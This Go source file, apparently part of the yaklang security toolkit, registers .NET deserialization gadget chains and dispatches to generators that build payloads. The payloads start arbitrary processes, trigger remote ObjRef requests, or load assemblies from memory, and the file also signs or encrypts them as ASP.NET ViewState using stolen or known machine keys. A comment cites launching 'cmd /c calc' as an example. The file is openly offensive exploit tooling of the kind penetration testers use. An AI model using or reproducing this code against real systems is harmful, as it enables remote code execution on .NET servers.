package dotnet

import (
	"fmt"
	"sort"
	"strings"

	"github.com/yaklang/yaklang/common/gadget"
)

// chainSpecs describes every .NET gadget exposed by this package together with the
// formatters each underlying constructor actually supports.
var chainSpecs = []gadget.ChainSpec{
	{
		Name:    "TypeConfuseDelegate",
		Aliases: []string{"TypeConfuseDelegateGadget", "TypeConfuse"},
		Family:  "Command Execution",
		Desc:    "SortedSet/ComparisonComparer delegate chain that invokes a process via Process.Start.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter},
	},
	{
		Name:    "TextFormattingRunProperties",
		Aliases: []string{"TextFormatting", "TFRP"},
		Family:  "Command Execution",
		Desc:    "WPF ResourceDictionary/XAML ObjectDataProvider payload that starts a process.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter, SOAPFormatter},
	},
	{
		Name:    "WindowsIdentity",
		Aliases: []string{"WindowsIdentityGadget"},
		Family:  "Command Execution",
		Desc:    "System.Security.Principal.WindowsIdentity wrapper around TypeConfuseDelegate.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter, SOAPFormatter},
	},
	{
		Name:    "ClaimsPrincipal",
		Aliases: []string{"ClaimsPrincipalGadget"},
		Family:  "Command Execution",
		Desc:    "System.Security.Claims.ClaimsPrincipal wrapper around TypeConfuseDelegate.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter, SOAPFormatter},
	},
	{
		Name:    "ObjectDataProvider",
		Aliases: []string{"ObjectDataProviderGadget", "ODP"},
		Family:  "Command Execution",
		Desc:    "JSON.NET ObjectDataProvider payload that starts a process.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{JSONFormatter},
	},
	{
		Name:    "DataSet",
		Aliases: []string{"DataSetGadget"},
		Family:  "DataSet",
		Desc:    "System.Data.DataSet chain embedding TextFormattingRunProperties as a byte array.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter, SOAPFormatter, SOAPFormatterWithExceptions},
	},
	{
		Name:    "DataSetTypeSpoof",
		Aliases: []string{"DataSetSpoof"},
		Family:  "DataSet",
		Desc:    "DataSet type-spoof variant embedding TextFormattingRunProperties as a byte array.",
		Params: []gadget.ParamSpec{
			{Name: "Program", Desc: "Executable to start", Kind: gadget.ParamString, Required: true},
			{Name: "ProgramArg", Desc: "Argument passed to the executable", Kind: gadget.ParamString, Default: ""},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter},
	},
	{
		Name:    "DataSetXMLDiffGram",
		Aliases: []string{"DataSetDiffGram", "XMLDiffGram"},
		Family:  "DataSet",
		Desc:    "DataSet XmlSchema/XmlDiffGram pair wrapping a base64-encoded inner payload.",
		Params: []gadget.ParamSpec{
			{Name: "Data", Desc: "Raw inner payload bytes to wrap", Kind: gadget.ParamBytes, Required: true},
		},
		Formatters: []string{BinaryFormatter},
	},
	{
		Name:    "ObjectRef",
		Aliases: []string{"ObjectRefGadget"},
		Family:  "Remoting",
		Desc:    "System.Runtime.Remoting.ObjRef chain that triggers a request to a remote URL.",
		Params: []gadget.ParamSpec{
			{Name: "URL", Desc: "Remote URL embedded in the ObjRef", Kind: gadget.ParamString, Required: true},
		},
		Formatters: []string{BinaryFormatter},
	},
	{
		Name:    "VeeamCryptoKeyInfo",
		Aliases: []string{"Veeam"},
		Family:  "Remoting",
		Desc:    "Veeam.Backup.Model.CDbCryptoKeyInfo chain wrapping an ObjectRef to a remote URL.",
		Params: []gadget.ParamSpec{
			{Name: "URL", Desc: "Remote URL embedded in the inner ObjRef", Kind: gadget.ParamString, Required: true},
		},
		Formatters: []string{BinaryFormatter},
	},
	{
		Name:    "DLLReflection",
		Aliases: []string{"DLL", "AssemblyLoad"},
		Family:  "Assembly Loading",
		Desc:    "Workflow/UnitySerializationHolder chain that loads an assembly from memory.",
		Params: []gadget.ParamSpec{
			{Name: "Data", Desc: "Raw .NET assembly/DLL bytes", Kind: gadget.ParamBytes, Required: true},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter},
	},
	{
		Name:    "AxHostStateDLL",
		Aliases: []string{"AxHostState", "AxHost"},
		Family:  "Assembly Loading",
		Desc:    "System.Windows.Forms.AxHost+State wrapper around the DLLReflection chain.",
		Params: []gadget.ParamSpec{
			{Name: "Data", Desc: "Raw .NET assembly/DLL bytes", Kind: gadget.ParamBytes, Required: true},
		},
		Formatters: []string{BinaryFormatter, LOSFormatter},
	},
}

// provider implements gadget.Provider and gadget.ViewStateWrapper for the .NET package.
type provider struct {
	specs  []gadget.ChainSpec
	byName map[string]int
}

var (
	_ gadget.Provider         = (*provider)(nil)
	_ gadget.ViewStateWrapper = (*provider)(nil)
)

// NewProvider returns the .NET gadget provider.
func NewProvider() gadget.Provider {
	return newProvider()
}

func newProvider() *provider {
	p := &provider{
		specs:  make([]gadget.ChainSpec, len(chainSpecs)),
		byName: make(map[string]int, len(chainSpecs)*3),
	}
	for idx, raw := range chainSpecs {
		// Deep-copy the spec and expose the optional formatter as a trailing
		// positional parameter, so legacy calls such as
		// `CreateDataSet cmd "/c calc" SOAPFormatter` keep working through
		// the CLI positional fallback.
		spec := cloneChainSpec(raw)
		if len(spec.Formatters) > 0 {
			spec.Params = append(spec.Params, gadget.ParamSpec{
				Name:    "Formatter",
				Desc:    "Serialization formatter (defaults to the first supported formatter)",
				Kind:    gadget.ParamString,
				Default: spec.Formatters[0],
			})
		}
		p.specs[idx] = spec

		p.byName[gadget.NormalizeName(spec.Name)] = idx
		// The upstream/pre-refactor API exposed every gadget as Create<Name>
		// (for example CreateTypeConfuseDelegate); accept both spellings.
		p.byName[gadget.NormalizeName("Create"+spec.Name)] = idx
		for _, alias := range spec.Aliases {
			key := gadget.NormalizeName(alias)
			if _, exists := p.byName[key]; !exists {
				p.byName[key] = idx
			}
		}
	}

	return p
}

// cloneChainSpec deep-copies every slice so callers cannot mutate provider
// state through List/Get results.
func cloneChainSpec(spec gadget.ChainSpec) gadget.ChainSpec {
	spec.Aliases = append([]string(nil), spec.Aliases...)
	spec.Params = append([]gadget.ParamSpec(nil), spec.Params...)
	spec.Formatters = append([]string(nil), spec.Formatters...)
	return spec
}

// Lang returns the canonical language name.
func (p *provider) Lang() string { return "dotnet" }

// Aliases returns alternative names callers may use for this provider.
func (p *provider) Aliases() []string { return []string{"net", "csharp", "aspx"} }

// List returns a deep copy of all registered chain specifications.
func (p *provider) List() []gadget.ChainSpec {
	out := make([]gadget.ChainSpec, len(p.specs))
	for i, spec := range p.specs {
		out[i] = cloneChainSpec(spec)
	}
	return out
}

// Get looks up a chain specification by forgiving name.
func (p *provider) Get(name string) (gadget.ChainSpec, bool) {
	idx, ok := p.byName[gadget.NormalizeName(name)]
	if !ok {
		return gadget.ChainSpec{}, false
	}

	return cloneChainSpec(p.specs[idx]), true
}

func (p *provider) resolveFormatter(spec gadget.ChainSpec, formatter string) (string, error) {
	if len(spec.Formatters) == 0 {
		return "", fmt.Errorf("dotnet: gadget %q does not declare any formatter", spec.Name)
	}
	if formatter == "" {
		return spec.Formatters[0], nil
	}

	key := gadget.NormalizeName(formatter)
	for _, supported := range spec.Formatters {
		if gadget.NormalizeName(supported) == key {
			return supported, nil
		}
	}

	return "", fmt.Errorf("dotnet: gadget %q does not support formatter %q (supported: %s)", spec.Name, formatter, strings.Join(spec.Formatters, ", "))
}

func positionalArg(req *gadget.Request, idx int) string {
	if idx < 0 || idx >= len(req.Args) {
		return ""
	}

	return req.Args[idx]
}

func missingParam(spec gadget.ChainSpec, name string) error {
	names := make([]string, 0, len(spec.Params))
	for _, param := range spec.Params {
		names = append(names, param.Name)
	}

	return fmt.Errorf("dotnet: gadget %q requires parameter %q (expected parameters: %s)", spec.Name, name, strings.Join(names, ", "))
}

// Generate builds a payload for the named gadget using req.
func (p *provider) Generate(name string, req *gadget.Request) ([]byte, error) {
	if req == nil {
		return nil, fmt.Errorf("dotnet: nil request for gadget %q", name)
	}

	spec, ok := p.Get(name)
	if !ok {
		names := make([]string, 0, len(p.specs))
		for _, s := range p.specs {
			names = append(names, s.Name)
		}
		sort.Strings(names)

		return nil, fmt.Errorf("dotnet: unknown gadget %q (available: %s)", name, strings.Join(names, ", "))
	}

	formatter, err := p.resolveFormatter(spec, req.Formatter)
	if err != nil {
		return nil, err
	}

	command := func() (string, string, error) {
		program := req.Program
		if program == "" {
			program = positionalArg(req, 0)
		}
		if program == "" {
			return "", "", missingParam(spec, "Program")
		}

		programArg := req.ProgramArg
		if programArg == "" {
			programArg = positionalArg(req, 1)
		}

		return program, programArg, nil
	}

	url := func() (string, error) {
		value := req.URL
		if value == "" {
			value = positionalArg(req, 0)
		}
		if value == "" {
			return "", missingParam(spec, "URL")
		}

		return value, nil
	}

	data := func() ([]byte, error) {
		if len(req.Data) == 0 {
			return nil, missingParam(spec, "Data")
		}

		return req.Data, nil
	}

	var (
		payload string
	)
	switch spec.Name {
	case "TypeConfuseDelegate":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateTypeConfuseDelegate(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "TextFormattingRunProperties":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateTextFormattingRunProperties(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "WindowsIdentity":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateWindowsIdentity(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "ClaimsPrincipal":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateClaimsPrincipal(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "ObjectDataProvider":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateObjectDataProvider(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "DataSet":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDataSet(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "DataSetTypeSpoof":
		program, programArg, err := command()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDataSetTypeSpoof(program, programArg, formatter)
		if err != nil {
			return nil, err
		}
	case "DataSetXMLDiffGram":
		raw, err := data()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDataSetXMLDiffGram(string(raw))
		if err != nil {
			return nil, err
		}
	case "ObjectRef":
		value, err := url()
		if err != nil {
			return nil, err
		}
		payload, err = CreateObjectRef(value, formatter)
		if err != nil {
			return nil, err
		}
	case "VeeamCryptoKeyInfo":
		value, err := url()
		if err != nil {
			return nil, err
		}
		payload, err = CreateVeeamCryptoKeyInfo(value, formatter)
		if err != nil {
			return nil, err
		}
	case "DLLReflection":
		raw, err := data()
		if err != nil {
			return nil, err
		}
		payload, err = CreateDLLReflection(raw, formatter)
		if err != nil {
			return nil, err
		}
	case "AxHostStateDLL":
		raw, err := data()
		if err != nil {
			return nil, err
		}
		payload, err = CreateAxHostStateDLL(raw, formatter)
		if err != nil {
			return nil, err
		}
	default:
		return nil, fmt.Errorf("dotnet: gadget %q is registered without a generator", spec.Name)
	}

	return []byte(payload), nil
}

// WrapViewState signs (legacy machineKey mode) or encrypts (modern Protect mode) an ASP.NET ViewState payload.
func (p *provider) WrapViewState(req *gadget.ViewStateRequest) (string, error) {
	if req == nil {
		return "", fmt.Errorf("dotnet: nil ViewState request")
	}
	if req.ValidationKey == "" {
		return "", fmt.Errorf("dotnet: ViewState validation key is required")
	}

	if req.DecryptionKey == "" {
		if req.Generator == "" {
			return "", fmt.Errorf("dotnet: ViewState generator is required for legacy MAC mode")
		}

		validationAlg := req.ValidationAlg
		if validationAlg == "" {
			validationAlg = "sha256"
		}

		return CreateViewstatePayloadWithAlg(string(req.Payload), req.ValidationKey, req.Generator, validationAlg)
	}

	if req.WebPath == "" {
		return "", fmt.Errorf("dotnet: ViewState web path is required for Protect mode")
	}

	validationAlg := req.ValidationAlg
	if validationAlg == "" {
		validationAlg = "sha256"
	}
	encryptionAlg := req.EncryptionAlg
	if encryptionAlg == "" {
		encryptionAlg = "aes"
	}

	return Protect(req.DecryptionKey, req.ValidationKey, validationAlg, encryptionAlg, req.WebPath, req.Payload)
}
